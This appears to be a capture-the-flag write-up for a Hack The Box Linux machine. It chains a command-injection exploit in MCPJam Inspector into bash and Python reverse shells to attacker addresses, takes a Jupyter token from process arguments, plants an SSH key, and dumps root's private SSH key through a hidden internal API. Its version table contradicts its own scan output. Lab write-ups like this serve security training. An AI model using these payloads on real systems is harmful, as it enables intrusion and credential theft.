# DevArea

<img width="100" height="443" alt="image" src="https://github.com/kittykrat/HacktheBox/blob/main/Boxes/DevHub/Images/dhublogo.png" />

## Linux - Medium

- [**User Flag**](https://github.com/kittykrat/HacktheBox/edit/main/Boxes/DevHub/devhub.md#user-flag)
- [**Root Flag**](https://github.com/kittykrat/HacktheBox/edit/main/Boxes/DevHub/devhub.md#root-flag)
- [**Key Takeaways & Lessons Learned**](https://github.com/kittykrat/HacktheBox/edit/main/Boxes/DevHub/devhub.md#key-takeaways--lessons-learned)

## User Flag

### TCP Port Scan:

First, we run an Nmap scan on our target IP to identify which TCP ports are open.

`sudo nmap -sC -sV -p- -T4 --min-rate 1000 -oN nmap_full.txt 10.129.XXX.XXX`

The results from the scan:

IMAGE


```
22/tcp   open  ssh     OpenSSH 8.9p1 Ubuntu 3ubuntu0.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 35:78:2e:79:0d:87:13:05:2f:53:8e:e7:3c:55:b6:4c (ECDSA)
|_  256 dd:56:8e:bc:da:b8:38:3e:9a:cd:0b:74:ee:53:85:f8 (ED25519)
80/tcp   open  http    nginx 1.18.0 (Ubuntu)
|_http-title: DevHub - Internal Development Platform
|_http-server-header: nginx/1.18.0 (Ubuntu)
6274/tcp open  unknown
| fingerprint-strings: 
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, Help, RPCCheck, SSLSessionReq: 
|     HTTP/1.1 400 Bad Request
|     Connection: close
|   GetRequest: 
|     HTTP/1.1 200 OK
|     access-control-allow-credentials: true
|     content-length: 466
|     content-type: text/html; charset=utf-8
|     vary: Origin
|     Date: Mon, 01 Jun 2026 19:28:58 GMT
|     Connection: close
|     <!doctype html>
|     <html lang="en">
|     <head>
|     <meta charset="UTF-8" />
|     <link rel="icon" type="image/svg+xml" href="/mcp_jam.svg" />
|     <meta name="viewport" content="width=device-width, initial-scale=1.0" />
|     <title>MCPJam Inspector</title>
|     <script type="module" crossorigin src="/assets/index-DRYhT9Xb.js"></script>
|     <link rel="stylesheet" crossorigin href="/assets/index-XvFRNbCs.css">
|     </head>
|     <body>
|     <div id="root"></div>
|     </body>
|     </html>
|   HTTPOptions, RTSPRequest: 
|     HTTP/1.1 204 No Content
|     access-control-allow-credentials: true
|     access-control-allow-methods: GET,HEAD,PUT,POST,DELETE,PATCH
|     vary: Origin
|     content-type: text/plain; charset=UTF-8
|     Date: Mon, 01 Jun 2026 19:28:58 GMT
|_    Connection: close
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port6274-TCP:V=7.99%I=7%D=6/1%Time=6A1DDD7D%P=x86_64-pc-linux-gnu%r(Get
SF:Request,290,"HTTP/1\.1\x20200\x20OK\r\naccess-control-allow-credentials
SF::\x20true\r\ncontent-length:\x20466\r\ncontent-type:\x20text/html;\x20c
SF:harset=utf-8\r\nvary:\x20Origin\r\nDate:\x20Mon,\x2001\x20Jun\x202026\x
SF:2019:28:58\x20GMT\r\nConnection:\x20close\r\n\r\n<!doctype\x20html>\n<h
SF:tml\x20lang=\"en\">\n\x20\x20<head>\n\x20\x20\x20\x20<meta\x20charset=\
SF:"UTF-8\"\x20/>\n\x20\x20\x20\x20<link\x20rel=\"icon\"\x20type=\"image/s
SF:vg\+xml\"\x20href=\"/mcp_jam\.svg\"\x20/>\n\x20\x20\x20\x20<meta\x20nam
SF:e=\"viewport\"\x20content=\"width=device-width,\x20initial-scale=1\.0\"
SF:\x20/>\n\x20\x20\x20\x20<title>MCPJam\x20Inspector</title>\n\x20\x20\x2
SF:0\x20<script\x20type=\"module\"\x20crossorigin\x20src=\"/assets/index-D
SF:RYhT9Xb\.js\"></script>\n\x20\x20\x20\x20<link\x20rel=\"stylesheet\"\x2
SF:0crossorigin\x20href=\"/assets/index-XvFRNbCs\.css\">\n\x20\x20</head>\
SF:n\x20\x20<body>\n\x20\x20\x20\x20<div\x20id=\"root\"></div>\n\x20\x20</
SF:body>\n</html>\n")%r(HTTPOptions,F0,"HTTP/1\.1\x20204\x20No\x20Content\
SF:r\naccess-control-allow-credentials:\x20true\r\naccess-control-allow-me
SF:thods:\x20GET,HEAD,PUT,POST,DELETE,PATCH\r\nvary:\x20Origin\r\ncontent-
SF:type:\x20text/plain;\x20charset=UTF-8\r\nDate:\x20Mon,\x2001\x20Jun\x20
SF:2026\x2019:28:58\x20GMT\r\nConnection:\x20close\r\n\r\n")%r(RTSPRequest
SF:,F0,"HTTP/1\.1\x20204\x20No\x20Content\r\naccess-control-allow-credenti
SF:als:\x20true\r\naccess-control-allow-methods:\x20GET,HEAD,PUT,POST,DELE
SF:TE,PATCH\r\nvary:\x20Origin\r\ncontent-type:\x20text/plain;\x20charset=
SF:UTF-8\r\nDate:\x20Mon,\x2001\x20Jun\x202026\x2019:28:58\x20GMT\r\nConne
SF:ction:\x20close\r\n\r\n")%r(RPCCheck,2F,"HTTP/1\.1\x20400\x20Bad\x20Req
SF:uest\r\nConnection:\x20close\r\n\r\n")%r(DNSVersionBindReqTCP,2F,"HTTP/
SF:1\.1\x20400\x20Bad\x20Request\r\nConnection:\x20close\r\n\r\n")%r(DNSSt
SF:atusRequestTCP,2F,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nConnection:\x2
SF:0close\r\n\r\n")%r(Help,2F,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nConne
SF:ction:\x20close\r\n\r\n")%r(SSLSessionReq,2F,"HTTP/1\.1\x20400\x20Bad\x
SF:20Request\r\nConnection:\x20close\r\n\r\n");
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

***

### Results (Relevant Ports):

| PORT       | STATE           | SERVICE  | VERSION  |
|:-------------:|:-------------:|:-------------:|:-------------:|
| 22/tcp | open |   ssh |   OpenSSH 9.6p1 |
| 80/tcp | open |    http |    Apache httpd 2.4.58 |
| 6274/tcp | open | unkown | MCPJam Inspector |

- Navigated to `http://devhub.htb:6274/#settings` and found version "MCPJam Version: v1.4.2"

- We google CVE's for this version and find `CVE-2026-23744` or `https://github.com/advisories/GHSA-232v-j27c-5pp6`

### Initial Foothold: MCPJam 1.4.2 RCE (mcp-dev)
The web application on port 6274 is **MCPJam v1.4.2** (an MCP inspector tool). The `/api/mcp/connect` endpoint has a command injection vulnerability that allows arbitrary command execution. We abuse it to get a reverse shell as the `mcp-dev` user.

#### Listener (attacker):

```
nc -lvnp 4444
```

#### Exploit (replace ATTACKER_IP and PORT):

```
curl -s http://devhub.htb:6274/api/mcp/connect \
  -H "Content-Type: application/json" \
  -d '{
    "serverConfig": {
      "command": "bash",
      "args": ["-c", "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1"],
      "env": {}
    },
    "serverId": "revshell"
  }'
```
You land as `mcp-dev` in `/opt/mcpjam/node_modules/@mcpjam/inspector`.

### Stabilise the Shell & Basic Enumeration

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm-256color
# Background with Ctrl+Z
stty raw -echo; fg
```

Check internal services:

```
ss -tlnp
ps aux
```

Discoveries:

- **Port 5000**: OPSMCP (internal tool), requires API key
- **Port 8888**: Jupyter server, running as `analyst` user
- Process `/home/analyst` (Jupyter) and root OPSMCP process

### Extracting Jupyter Token and Gaining Analyst Shell

Read Jupyter command line from process 1037:

```
cat /proc/1037/cmdline | tr '\0' ' '
```

Output reveals token:

```
... --ServerApp.token=a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7
```

Set up SSH port forwarding for Jupyter access (first add your SSH key to mcp-dev):

```
# On target (as mcp-dev)
mkdir -p ~/.ssh
echo "ssh-rsa AAAA... your public key" > ~/.ssh/authorized_keys
chmod 700 ~/.ssh; chmod 600 ~/.ssh/authorized_keys
```

From attacker, forward a local port:

```
ssh -i mcp-dev.key -L 8889:127.0.0.1:8888 mcp-dev@devhub.htb
```

Open browser to:

```
http://localhost:8889/lab?token=a7f3b2c9d8e1f4a5b6c7d8e9f0a1b2c3d4e5f6a7
```

Create a Python 3 notebook and execute a reverse shell (listener on port 5555):

```
import os,pty,socket
s=socket.socket()
s.connect(("10.10.15.4",5555))
[os.dup2(s.fileno(),fd) for fd in (0,1,2)]
pty.spawn("/bin/bash")
```

Receive shell as analyst. Grab user flag:

```
cat /home/analyst/user.txt
```


### Privilege Escalation: OPSMCP to Root

Enumerate OPSMCP source:

```
cat /opt/opsmcp/server.py
```

Find:

- API key: `opsmcp_secret_key_4f5a6b7c8d9e0f1a`
- Hidden tool `ops._admin_dump` with `target: ssh_keys` dumps root SSH private key.

Request root SSH key via OPSMCP API (as analyst):

```
curl -s http://127.0.0.1:5000/tools/call \
  -H "X-API-Key: opsmcp_secret_key_4f5a6b7c8d9e0f1a" \
  -H "Content-Type: application/json" \
  -d '{"name":"ops._admin_dump","arguments":{"target":"ssh_keys","confirm":true}}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['root_private_key'])" > /tmp/root.key
```

Copy the key content to your attacker machine and fix permissions:

```
chmod 600 root.key
ssh -i root.key root@devhub.htb
```

Grab root flag:

```
cat /root/root.txt
```

### Summary

1. **MCPJam RCE** → `mcp-dev` shell.

2. **Internal enumeration** → Jupyter token + OPSMCP hidden API.

3. **Jupyter code execution** → `analyst` shell + user flag.

4. **OPSMCP root SSH key dump** → root access + root flag.

Tools used: _curl, netcat, SSH, JupyterLab, Python reverse shell._
